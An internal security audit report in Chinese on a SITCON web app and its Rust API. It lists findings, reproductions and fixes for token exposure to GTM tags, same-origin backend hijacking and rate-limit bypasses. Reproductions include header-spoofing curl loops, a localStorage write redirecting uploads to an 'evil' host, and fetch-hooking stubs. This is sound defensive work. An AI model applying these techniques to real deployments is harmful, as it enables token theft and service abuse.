# T1 前期威脅檢查報告

- 範圍：`crates/api/**`（A3）、`apps/web/src/{api,auth,data,analytics}/**`（B8），依 `docs/impl/PLAN-impl.md` §2.5。
- 基準：main `0a88615`。只出報告，沒有改任何程式碼。
- 環境：API 以 `APP_ENV=production` 在本機 `127.0.0.1:18461` 執行（自己的 Postgres，compose project `t1-threat`，port 55461）；前端用 Vite dev server `localhost:15461`，以 Playwright（iPhone 15 profile）重現。
- 證據目錄：`evidence/T1/`（已在 `.gitignore`，不 commit）。瀏覽器重現腳本 `evidence/T1/t1-browser.cjs`。

## 嚴重度定義

| 等級 | 意義 |
| --- | --- |
| 高 | 正式環境中，現實存在的第三方可以拿到使用者的 GitHub token、刪除權或原始資料 |
| 中 | 需要特定條件（部署設定、同 origin 的其他頁面）才能利用，或會讓安全承諾（例如 revoke）失效 |
| 低 | 縱深防禦或設定防呆 |
| 資訊 | 已接受的風險或之後的任務要注意的事 |

## 發現總表

| ID | 嚴重度 | 標題 | 負責任務 |
| --- | --- | --- | --- |
| F-WEB-2 | 高 | GTM 讀得到 sessionStorage 裡的刪除 token 與原始 payload | B8（儲存）、C7（GTM 規則）、coordinator 決策 |
| F-WEB-3 | 高 | identity token 在載入 GTM 的頁面上使用，fetch 被 hook 就外洩 | B8、C6b、C7 |
| F-WEB-1 | 中 | 同 origin 其他頁面可寫 localStorage，預先「確認」不在白名單的後端 | B8 |
| F-WEB-4 | 中 | revoke 只做一次；429、斷線、關分頁都會讓 grant 留著 | B8、A3 |
| F-API-1 | 中 | 信任的 proxy 沒送 XFF 時，改信 client 可控的 `X-Real-IP`/`Forwarded` | A3 |
| F-API-3 | 中 | production 允許 `TRUSTED_PROXIES` 為空；在反向代理後面所有人共用一個 bucket | A3、D4 |
| F-API-2 | 低 | IPv6 以 /128 為 key，一個 /64 可以無限換 bucket | A3 |
| F-WEB-5 | 低 | callback 頁的 code 在網址列與 same-origin Referer 中；`/auth/github` 目前不會清除 | C1、A2 |
| F-API-4 | 低 | origin pattern 的「太寬」檢查不認得 public suffix（`*.pages.dev`、`*.github.io`） | A3 |
| F-API-5 | 低 | log 遮罩沒有 percent-decode 參數名稱 | A3 |
| F-API-7 | 低 | `github/token` 不檢查 `redirect_uri` 是否為本前端 | A3 |
| F-API-6 | 資訊 | 未知欄位名稱會出現在錯誤的 `pointer` | A3 |
| I-1 | 資訊 | 共用 sitcon.org origin：同 origin 頁面能直接操控本 app 的視窗 | coordinator |
| I-2 | 資訊 | `config.json` 的寫入者等於完全控制（後端白名單、GTM id） | D4 |
| I-3 | 資訊 | SSE 端點尚未實作，列出 B6b 要遵守的條件 | B6b |
| DEP | — | `pnpm audit` 與 `cargo audit` 都沒有已知漏洞 | D4 |

另外有通過的檢查，列在最後的「通過項目」。

---

## F-WEB-2（高）GTM 讀得到刪除 token 與原始 payload

**位置**：`apps/web/src/data/uploads.ts`（`recordUpload` 把含 token 的 `deleteLink` 存進 sessionStorage）、`apps/web/src/data/store.ts`（`rememberPayloadRaw`）、`apps/web/src/analytics/index.ts`（`loadGtm` 在 `/` 等非敏感路由載入 GTM）。

**問題**：analytics 白名單只限制 app 自己推進 `dataLayer` 的內容。GTM 容器裡的任何 tag（包含 SITCON 網站組加的 Pixel 或其他第三方）跟 app 跑在同一個 document，可以直接讀 sessionStorage。PLAN §2.5 把 sessionStorage 當成「比 localStorage 安全」，但對 GTM 來說兩者一樣。

**重現**：`node evidence/T1/t1-browser.cjs http://localhost:15461`（F-WEB-2 段）。用一個 stub 取代 `gtm.js`，stub 每 50ms 複製一次 sessionStorage。

**實際輸出**（`evidence/T1/browser.txt`）：

```
GTM loaded on /: true
what the GTM tag read: {"unwrapped.uploads":"[{\"id\":\"T1upload00\",\"kind\":\"card\",\"deleteLink\":\"http://localhost:15461/me#del=T1upload00.T1CANARYdeletetoken0123456789abcdefghijklmn\",...}]","unwrapped.payload":"SC42:T1CANARY-raw-payload"}
```

**影響**：任何 tag 都能刪掉使用者的上傳，並拿走整份年度資料（SC42 字串）。正在 OAuth 流程中時，也能讀到 `unwrapped.oauth` 裡的 PKCE verifier 與 state。

**建議修法**（擇一或組合，需要 coordinator 決定）：
1. 刪除連結只顯示給使用者自己保存，sessionStorage 只存 `{id, kind, createdAt}`，不存 token。「我的上傳」要刪除時，請使用者貼回連結，或走 GitHub 重新登入。
2. `payloadRaw` 預設不存；如果要存，也不要在載入 GTM 的頁面上存。
3. 從根本解決：任何頁面一旦有年度資料或 token 就不要載入 GTM（例如只在 `/` 首頁載入，story、cards、me 都不載入），或把 GTM 放進 sandboxed iframe。
4. 加一個測試：載入 GTM stub 後掃描 sessionStorage，裡面不能出現 token 形狀的字串。

---

## F-WEB-3（高）identity token 在載入 GTM 的頁面上使用

**位置**：`apps/web/src/auth/github.ts`（`completeGitHubLogin` 的 identity 分支把 token 放在記憶體裡最多 5 分鐘；`withIdentityToken` 在 `returnTo` 頁面使用）、`apps/web/src/app/startup.ts`（每次導航到非敏感路由都會 `loadGtm`）。

**問題**：identity 登入完成後，SPA 導航到 `returnTo`（例如 `/groups/...`）。這不是敏感路由，所以會載入 GTM。之後 `withIdentityToken` 呼叫 fetch，`Authorization: GitHub <token>` 標頭和 revoke 的 body 都會經過被 tag 改寫的 `window.fetch`。

**重現**：`node evidence/T1/t1-browser.cjs http://localhost:15461`（F-WEB-3 段）。

**實際輸出**：

```
captured by the GTM fetch hook: [{"url":"https://api.t1.test/v1/groups/x/members","authorization":"GitHub gho_T1CANARYidentity","body":""},{"url":"https://api.t1.test/v1/github/revoke","authorization":null,"body":"{\"token\":\"gho_T1CANARYidentity\"}"}]
```

**影響**：token 的 scope 是 `read:user user:email`，可以讀到使用者的私人 email。tag 可以在 revoke 前先用掉 token，也可以攔下 revoke 請求，讓 token 一直有效。

**建議修法**：
1. 需要 identity token 的流程（加入社群卡、刪除上傳）都放在敏感路由底下，例如 `/me/...`，或者把 `SENSITIVE_SEGMENTS` 擴充到 `groups`。這條規則要讓 C7 的 GTM 路由測試涵蓋。
2. 更穩的做法：GTM 只要在這個分頁載入過一次就不會卸載，所以 SPA 內的任何 token 使用都不安全。如果要用 identity，callback 後強制整頁載入，在乾淨的 document（敏感路由、沒有 GTM）完成請求並 revoke，再導回原頁。
3. 測試：在 GTM stub hook fetch 的狀態下跑 identity 流程，斷言 hook 沒看到 `gho_`。

---

## F-WEB-1（中）同 origin 頁面可以預先「確認」不在白名單的後端

**位置**：`apps/web/src/api/backend.ts`（`readBackendSetting`、`resolveBackend`）、`apps/web/src/data/storage.ts`。

**問題**：`/settings` 的選擇和「使用者已確認這個 host」的旗標都存在 localStorage 的 `unwrapped.backend`。sitcon.org 上任何頁面（或 GTM tag）只要寫一行 `localStorage.setItem('unwrapped.backend', '{"base":"https://evil","confirmed":true}')`，app 就會直接改用惡意後端，不會跳出 PLAN 要求的 Dialog。

**重現**：`node evidence/T1/t1-browser.cjs http://localhost:15461`（F-WEB-1 段）。先在 `/privacy`（代表 sitcon.org 的其他頁面）寫 localStorage，再開 `/`。

**實際輸出**：

```
other page wrote localStorage[unwrapped.backend] = {"base":"https://evil.t1.test","confirmed":true}
app backend slice after reload: {"base":"https://evil.t1.test","origin":"settings","untrusted":true,"confirmed":true,"status":"online",...,"needsDialog":false,"usable":true}
requests the app sent to the attacker backend without any dialog: ["GET https://evil.t1.test/v1/meta","GET https://evil.t1.test/v1/meta"]
```

**影響**：GitHub OAuth 仍然被擋（`canUseGithubLogin` 要求 `!untrusted`，這點有效）。但之後的上傳都會送到攻擊者的後端，包括卡片、宇宙雙胞胎（城市、年齡勾選）和問題牆內容。

**建議修法**：
1. 不要把 `confirmed` 存起來。不在白名單的後端每次啟動都要重新確認，或者只把確認放在記憶體裡（同一個分頁有效）。
2. 在 Dialog 裡顯示 host，並且說明「這個設定可能是別的頁面寫的」。
3. 測試：localStorage 預先寫好 `confirmed:true` 時，`needsBackendConfirmation` 仍要回傳 true。

---

## F-WEB-4（中）revoke 不保證會執行

**位置**：`apps/web/src/auth/github.ts` 的 `revokeAndForget`；`crates/api/src/github.rs` 的 `router`（revoke 的 rate limit 是 burst 5、每 5 秒補 1）。

**問題**：
- 先把 token 從記憶體清掉才送 revoke，失敗時直接吞掉錯誤，所以沒辦法重試。
- `getApi()` 回傳 null 時，什麼都不送就 return。
- 關分頁或離開頁面時沒有 `pagehide` / `keepalive` 處理；identity token 靠 5 分鐘的 `setTimeout`，分頁一關就不會執行。
- revoke 跟 token 交換共用很緊的 per-IP 限制。SITCON 會場的 Wi-Fi 是 NAT，很多人共用一個 IP，很容易收到 429。如果同時遇到 F-API-3，全世界的使用者會共用一個 bucket。

**重現**：`node evidence/T1/t1-browser.cjs http://localhost:15461`（F-WEB-4 段：mock 後端對 revoke 回 429，然後把 `backend.base` 設成 null）。API 端的 429 證據見 `evidence/T1/ratelimit.txt` A 段。

**實際輸出**：

```
revoke responses seen: ["429 https://api.t1.test/v1/github/revoke"]
token left in memory (both null, so no retry is possible): {"afterA":null,"afterB":null}
```

```
### A. TRUSTED_PROXIES empty, direct peer, spoofed XFF/X-Real-IP rotating per request (8 requests)
502 502 502 502 502 429 429 429
```

**影響**：PLAN 承諾「查完立刻呼叫 revoke」，實際上在常見情況會失效。GitHub OAuth token 一直沒用到才會過期（約一年），所以 grant 會一直留在使用者帳號上。

**建議修法**：
- B8：revoke 失敗（429 依 `Retry-After`、5xx、網路錯誤）時，把 token 留在一個只有 revoke 能讀的閉包裡，重試幾次。`pagehide` 時用 `fetch(..., {keepalive: true})` 送出（`content-type: application/json` 需要 preflight；可以考慮讓後端接受 `text/plain` 的 JSON body，避免 preflight）。`getApi()` 為 null 時，改用 pending 記錄裡的 backend base 建 client。
- A3：revoke 用比 token 交換寬鬆許多的限制，例如 burst 30；revoke 只會讓 token 失效，被濫用的風險很低。

---

## F-API-1（中）信任的 proxy 沒送 XFF 時，改信 client 可控的標頭

**位置**：`crates/api/src/middleware.rs` 的 `ClientIpKeyExtractor::extract`。peer 在 `TRUSTED_PROXIES` 內但請求沒有 `x-forwarded-for` 時，會改用 `SmartIpKeyExtractor`，也就是讀 `x-real-ip` / `forwarded`。

**問題**：如果 proxy 不送 XFF，又原封轉發 client 送來的 `X-Real-IP`，攻擊者每個請求換一個值就能繞過 rate limit。

**重現**（`TRUSTED_PROXIES=127.0.0.1`，body 是 `{"token":""}`，所以不會打到 GitHub；400 代表通過了 limiter）：

```sh
for i in $(seq 1 8); do curl -s -o /dev/null -w '%{http_code} ' -X POST \
  -H 'content-type: application/json' -H "x-real-ip: 198.51.100.$i" \
  -d '{"token":""}' http://127.0.0.1:18461/v1/github/revoke; done
```

**實際輸出**（`evidence/T1/ratelimit.txt` C 段；B 段是對照組，proxy 會附加 XFF 時正確限流）：

```
### B. proxy appends real client (203.0.113.5) after a spoofed left-most hop rotating per request (8 requests)
400 400 400 400 400 429 429 429
### C. trusted proxy that does NOT set X-Forwarded-For, client-controlled X-Real-IP rotating (8 requests)
400 400 400 400 400 400 400 400
```

**建議修法**：拿掉 `SmartIpKeyExtractor` 的 fallback。信任的 peer 沒有 XFF 時，key 就是 peer 本身。或者新增設定 `CLIENT_IP_HEADER`，明確指定一個由 proxy 覆寫的標頭（例如 Cloudflare 的 `CF-Connecting-IP`）。單元測試補「trusted peer、只有 X-Real-IP」的情況。

---

## F-API-3（中）production 允許 `TRUSTED_PROXIES` 為空

**位置**：`crates/api/src/config.rs`。`TRUSTED_PROXIES` 不是必填，production 也一樣。

**問題**：API 實際上會放在反向代理（或 PaaS ingress）後面。只要漏設這個值，所有請求的 peer 都是 proxy，全世界的使用者共用一個 bucket。`github/token` 會變成全域每 5 秒 1 次，等於任何人用 curl 就能讓登入功能停擺。

**重現**：production 設定下啟動 log 顯示 `trusted_proxies=0`（`evidence/T1/server.log`）。共用 bucket 的效果見 `evidence/T1/ratelimit.txt` A 段：同一個 peer 不管 XFF 怎麼換，第 6 個請求起都是 429。

```
configuration loaded env=Production ... trusted_proxies=0
502 502 502 502 502 429 429 429
```

（A 段的 502 是因為用了假的 client secret，revoke 真的送到了 api.github.com，GitHub 拒絕；這不影響 limiter 的結論。）

**建議修法**：
- A3：production 要求必須明確設定 `TRUSTED_PROXIES`，直連時可以設成 `none`；或至少在啟動 log 印出 warn。
- D4：部署文件寫明這個值要設成哪個 ingress 的 IP 範圍。

---

## F-API-2（低）IPv6 以單一位址為 key

**位置**：`ClientIpKeyExtractor`，key 是完整的 `IpAddr`。

**重現**（`TRUSTED_PROXIES=127.0.0.1`）：

```sh
for i in $(seq 1 8); do curl -s -o /dev/null -w '%{http_code} ' -X POST \
  -H 'content-type: application/json' -H "x-forwarded-for: 2001:db8:1:2::$i" \
  -d '{"token":""}' http://127.0.0.1:18461/v1/github/revoke; done
```

**實際輸出**（`evidence/T1/ratelimit.txt` D、E 段）：

```
### D. one IPv6 /64, rotating interface id in the hop the proxy appends (8 requests)
400 400 400 400 400 400 400 400
### E. control: same single IPv6 address (8 requests)
400 400 400 400 400 429 429 429
```

**建議修法**：IPv6 位址先遮成 /64 再當 key（`canonical_ip` 之後再做）。補單元測試。

---

## F-WEB-5（低）callback 的 code 在網址與 same-origin Referer 中

**位置**：`apps/web/src/routes/auth/route.tsx` 目前是 placeholder，沒有呼叫 `completeGitHubLogin`，所以 `scrubSensitiveUrl` 不會執行。`apps/web/index.html` 沒有 Referrer-Policy。

**重現**：`node evidence/T1/t1-browser.cjs http://localhost:15461`（F-WEB-5 段）。

**實際輸出**：

```
GET http://localhost:15461/config.json  Referer: http://localhost:15461/auth/github?code=T1CANARYcode&state=T1state
GET https://api.t1.test/v1/meta  Referer: http://localhost:15461/
address bar after load: http://localhost:15461/auth/github?code=T1CANARYcode&state=T1state
```

跨 origin 的請求只帶 origin（瀏覽器預設的 `strict-origin-when-cross-origin`），這部分沒問題。同 origin 的 `config.json` 會帶上完整網址，所以 code 會進 sitcon.org 靜態主機的 access log。code 只能用一次，又綁了 PKCE，所以風險低。

**建議修法**：
- C1：`/auth/github` route 一掛載就**同步**呼叫 `completeGitHubLogin()`（它第一行就是 scrub），而且要在 `beforeLoad` 執行，不要等 component render 完。E2E 斷言 callback 後網址列沒有 `code`。
- A2 或 S0（`index.html` 的擁有者）：加上 `<meta name="referrer" content="no-referrer">`，或至少 `strict-origin`。

---

## F-API-4（低）origin pattern 的「太寬」檢查不認得 public suffix

**位置**：`OriginPattern::parse`，只要求最後一個 `*` 之後至少有兩個點。

**重現**：

```sh
CORS_ALLOWED_ORIGIN_PATTERNS='https://*.pages.dev' APP_ENV=production ... ./unwrapped-api
```

**實際輸出**（`evidence/T1/cors-patterns.txt`）：

```
### CORS_ALLOWED_ORIGIN_PATTERNS=https://*.pages.dev (APP_ENV=production)
... configuration loaded env=Production ... patterns=1
### CORS_ALLOWED_ORIGIN_PATTERNS=https://*.github.io (APP_ENV=production)
... configuration loaded env=Production ... patterns=1
### CORS_ALLOWED_ORIGIN_PATTERNS=https://*.vercel.app (APP_ENV=production)
... configuration loaded env=Production ... patterns=1
### CORS_ALLOWED_ORIGIN_PATTERNS=https://*.org (APP_ENV=production)
... invalid configuration: origin pattern "https://*.org" is too broad
```

`*.pages.dev` 會允許任何人開的 Cloudflare Pages 專案。`.env.example` 的範例 `https://*.unwrapped.pages.dev` 是安全的，但只要少打一段就會變成全開。

**建議修法**：用 public suffix list（例如 `psl` crate，屬於新增依賴，需要 coordinator 同意），要求 `*` 之後至少有「registrable domain」。或者用硬編碼的拒絕清單（`pages.dev`、`github.io`、`vercel.app`、`netlify.app`、`workers.dev`），再加上 production 禁用 pattern 的選項。

---

## F-API-5（低）log 遮罩沒有 percent-decode 參數名稱

**位置**：`middleware::redact_query`。

**重現**：

```sh
curl -s -o /dev/null "http://127.0.0.1:18461/v1/meta?code=CANARY1&access_token=CANARY2&co%64e=CANARY3&access%5Ftoken=CANARY4&state=STATEVAL"
grep CANARY evidence/T1/server-trusted.log
```

**實際輸出**（`evidence/T1/log-masking.txt`）：

```
query="code=[redacted]&access_token=[redacted]&co%64e=CANARY3&access%5Ftoken=[redacted]&state=STATEVAL"
```

`Authorization`（CANARY5）、`Cookie`（CANARY6）與 revoke body（CANARY8）都沒有出現在 log 裡，這部分正確。

**建議修法**：比對前先 percent-decode 參數名稱，或者乾脆只記錄白名單參數名稱的值，其他一律 `[redacted]`。前端目前不會把機密放在 query，所以風險低。

---

## F-API-7（低）`github/token` 不檢查 `redirect_uri`

**位置**：`github::validate_token_request` 只檢查 `redirect_uri` 是不是 http(s) URL。

**問題**：GitHub 對 OAuth App 的 `redirect_uri` 採「子路徑」比對。如果 OAuth App 的 callback 登記成 `https://sitcon.org/`，那麼 sitcon.org 上任何路徑都可以當 redirect，code 就可能落在沒有 scrub、有 GTM 的頁面上。

**建議修法**：
- A3：要求 `redirect_uri == FRONTEND_URL + "auth/github"`（FRONTEND_URL 已經是必填）。
- D4 部署文件：每個環境的 OAuth App callback 要登記完整路徑 `https://sitcon.org/2027/unwrapped/auth/github`，不能只登記網域。

另外說明：`github/token` 和 `github/revoke` 是公開端點，任何人都能用 curl 呼叫（CORS 不是驗證機制）。因為走 PKCE，沒有 verifier 就換不到 token，這等同 public client，可以接受。

---

## F-API-6（資訊）未知欄位名稱出現在錯誤的 `pointer`

**重現**：

```sh
curl -s -X POST -H 'content-type: application/json' -d '{"token":"x","CANARY_FIELD":"CANARY_VALUE"}' http://127.0.0.1:18461/v1/github/revoke
```

**實際輸出**（`evidence/T1/body-errors.txt`）：

```
{"type":".../bad-request","title":"Malformed request","status":400,"detail":"The body does not match the schema.",...,"errors":[{"pointer":"/CANARY_FIELD","detail":"invalid value"}]}
```

值（`CANARY_VALUE`）沒有出現，欄位名稱長度上限 64 而且不含空白，回應是 JSON。這只是把請求者自己送的名稱回給請求者，沒有洩漏。前端如果把 `pointer` 渲染到畫面上，要當作不可信文字處理。

---

## I-1（資訊）共用 sitcon.org origin

同 origin 的頁面除了讀寫 storage（F-WEB-1、F-WEB-2），也能 `window.open` 本 app，然後直接在它的 document 裡執行程式碼、改寫 `fetch`。只要 sitcon.org 任何一頁有 XSS，本 app 記憶體裡的 token 就保不住。PLAN 已經接受同 origin，但這代表「token 只放記憶體」的防線，最多只能防到同 origin 沒有被攻破為止。

**建議**：如果可行，前端改放在獨立子網域（例如 `unwrapped.sitcon.org`），可以一次解決 F-WEB-1、F-WEB-2 與 I-1 的大部分問題。這是 coordinator 或使用者層級的決定。

## I-2（資訊）`config.json` 的信任邊界

`config.json` 決定 `apiBase`、`allowedBackends` 與 `gtmId`。能改它的人可以把 OAuth 導到自己的後端（它會被當成白名單），也可以換掉 GTM 容器。`parseDeployConfig` 的格式驗證是正確的（https、GTM id 格式），但信任邊界等於靜態主機的寫入權限。D4 部署文件要寫明 `config.json` 的變更也要經過 review。

## I-3（資訊）SSE 端點尚未實作

main 上 `/v1/questions/stream` 回 404（`evidence/T1/sse.txt`），CORS 標頭正常。給 B6b 的條件：
- 只推已核准的問題，因為 CORS 擋不了直接連線，這個 stream 實際上是公開的。
- 推送前跳脫並截斷文字，不推送任何審核用的欄位。
- 限制每個 IP 的同時連線數，設定 idle timeout 與 heartbeat；body limit 對 SSE 沒有作用。
- 走同一個 CORS layer（EventSource 跨 origin 時也會送 `Origin`），不要另開 `*`。

---

## 依賴套件

| 指令 | 結果 | 證據 |
| --- | --- | --- |
| `pnpm audit` | `No known vulnerabilities found`（exit 0） | `evidence/T1/pnpm-audit.txt` |
| `pnpm audit --prod` | `No known vulnerabilities found`（exit 0） | `evidence/T1/pnpm-audit-prod.txt` |
| `scripts/cargo.sh audit`（cargo-audit 0.23.0，1597 筆 advisory，掃描 303 個 crate） | 沒有漏洞也沒有警告（exit 0） | `evidence/T1/cargo-audit.txt` |

D4 的 `security.yml` 照計畫每週跑 `cargo audit` 與 `pnpm audit`，之後新增的依賴才會被檢查到。

---

## 通過項目

以下項目檢查過，沒有發現問題（證據在 `evidence/T1/cors.txt`、`evidence/T1/body-errors.txt`）。

**CORS**（production，白名單 `https://sitcon.org,https://unwrapped.sitcon.org`，pattern `https://*.preview.sitcon.org`）：

| Origin | `access-control-allow-origin` |
| --- | --- |
| `https://sitcon.org` | 有（回傳同值） |
| `https://evil-sitcon.org` | 無 |
| `https://sitcon.org.evil.com` | 無 |
| `null` | 無 |
| `https://SITCON.org` | 無 |
| `https://sitcon.org.` | 無 |
| `http://sitcon.org` | 無 |
| `https://sitcon.org:443` | 無 |
| `https://pr-1.preview.sitcon.org` | 有 |
| `https://a.b.preview.sitcon.org` | 無 |

- 每個回應都有 `vary: origin`；從不送 `access-control-allow-credentials`。
- preflight：`allow-methods: GET,POST,DELETE`、`allow-headers: content-type,authorization`、`max-age: 600`。對 `PUT` 或 `x-evil` 的 preflight 回應裡沒有這些方法和標頭，所以瀏覽器會擋下。不在白名單的 origin 做 preflight 時沒有 ACAO。
- `expose-headers: retry-after,x-request-id`。
- 啟動時就拒絕 production 的 `*`、大寫、結尾斜線、帶路徑或帶預設 port 的 origin（`config.rs` 的單元測試已涵蓋）。

**後端其他項目**：
- 不信任的 peer 偽造 XFF 或 X-Real-IP 都沒有效果（ratelimit A 段）；proxy 附加真實 IP 時，取最右邊不信任的那一跳（B 段）。
- body 上限 16 KB：有 Content-Length 和 chunked 兩種都回 413 problem+json。
- 404、405、JSON 語法錯誤、型別錯誤、錯誤的 content-type 都回通用訊息，不帶輸入值、不帶內部資訊；sqlx 錯誤只寫進 server log。
- 惡意的 `x-request-id` 會被換成 UUID。
- `Authorization`、`Cookie` 和 request body 不會進 log；token 交換回應帶 `cache-control: no-store`；outbound client 不跟隨 redirect。

**OAuth（B8）**：
- PKCE S256，verifier 用 32 bytes 亂數；state 用 16 bytes 亂數，比對後刪除 pending 記錄，10 分鐘過期。
- callback 的後端必須和出發時相同（`backend-mismatch`），而且必須在白名單內；確認過的非白名單後端也不能登入。
- token 不寫入任何 storage；`?api=` 只在 dev build 有效；所有 fetch 都是 `credentials: 'omit'`。
- analytics 只送白名單事件，GTM 不在 `/auth`、`/settings`、`/me` 載入，載入前先 scrub 網址。

---

## 重現環境與指令

```sh
DB_PORT=55461 docker compose -p t1-threat up -d db
scripts/cargo.sh build -p unwrapped-api
# env：APP_ENV=production、CORS_ALLOWED_ORIGINS=https://sitcon.org,https://unwrapped.sitcon.org、
# CORS_ALLOWED_ORIGIN_PATTERNS=https://*.preview.sitcon.org、假的 GITHUB_CLIENT_ID/SECRET、
# PORT=18461、TRUSTED_PROXIES 依段落為空或 127.0.0.1
./unwrapped-api > evidence/T1/server.log
pnpm --filter web exec vite --port 15461 --strictPort
node evidence/T1/t1-browser.cjs http://localhost:15461 > evidence/T1/browser.txt
```

注意：ratelimit A 段與 log-masking 的 CANARY8 請求，因為 body 是合法的 token 形狀，後端真的用假的 client secret 呼叫了 api.github.com 的 revoke API（GitHub 拒絕，回 502）。其他段落都用空 token，請求不會離開本機。
